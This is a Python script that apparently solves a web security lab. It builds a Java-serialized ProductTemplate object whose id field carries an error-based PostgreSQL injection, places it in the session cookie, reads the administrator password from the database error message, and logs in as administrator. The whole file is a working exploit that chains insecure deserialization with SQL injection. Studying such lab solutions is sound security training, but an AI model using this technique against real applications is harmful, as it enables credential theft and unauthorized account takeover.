import sys
import os
import struct
import base64
import re
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../.."))
from utils.base import LabSession

lab = LabSession()

# Step 1: build a Java-serialized ProductTemplate with error-based SQL injection.
#
# ProductTemplate (data.productcatalog, serialVersionUID=1L) has one String field: id.
# Its readObject() embeds id directly in:
#   SELECT * FROM products WHERE id = '<id>' LIMIT 1
# PostgreSQL runs as 'postgres' superuser, so we can cast to INT to get
# the target string into the error message.

def make_product_template(id_value: str) -> bytes:
    class_name = b"data.productcatalog.ProductTemplate"
    type_desc  = b"Ljava/lang/String;"
    id_bytes   = id_value.encode("utf-8")

    buf = bytearray()
    buf += b"\xac\xed\x00\x05"                           # magic + stream version
    buf += b"\x73"                                        # TC_OBJECT
    buf += b"\x72"                                        # TC_CLASSDESC
    buf += struct.pack(">H", len(class_name)) + class_name
    buf += struct.pack(">q", 1)                           # serialVersionUID = 1L
    buf += b"\x02"                                        # SC_SERIALIZABLE
    buf += b"\x00\x01"                                    # 1 field
    buf += b"\x4c"                                        # field type 'L' (Object)
    buf += b"\x00\x02" + b"id"                            # field name: "id"
    buf += b"\x74"                                        # TC_STRING (type descriptor)
    buf += struct.pack(">H", len(type_desc)) + type_desc
    buf += b"\x78"                                        # TC_ENDBLOCKDATA
    buf += b"\x70"                                        # TC_NULL (no superclass)
    buf += b"\x74"                                        # TC_STRING (id value)
    buf += struct.pack(">H", len(id_bytes)) + id_bytes
    return bytes(buf)

# Error-based extraction: CAST the password to INTEGER forces PostgreSQL to
# include the value in its "invalid input syntax for type integer" error message.
injection = "' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS INT)--"
payload = make_product_template(injection)
cookie  = base64.b64encode(payload).decode()

lab.info("Sending gadget chain with error-based SQL injection...")
resp = lab.get("/", cookies={"session": cookie})

match = re.search(r'invalid input syntax for type integer: &quot;([^&]+)&quot;', resp.text)
if not match:
    match = re.search(r"invalid input syntax for type integer: \"([^\"]+)\"", resp.text)
if not match:
    lab.fail(f"Could not extract password from error. Response snippet:\n{resp.text[:1000]}")

admin_password = match.group(1)
lab.info(f"Administrator password: {admin_password}")

# Step 2: log in as administrator
lab.login("administrator", admin_password)
lab.check_solved()
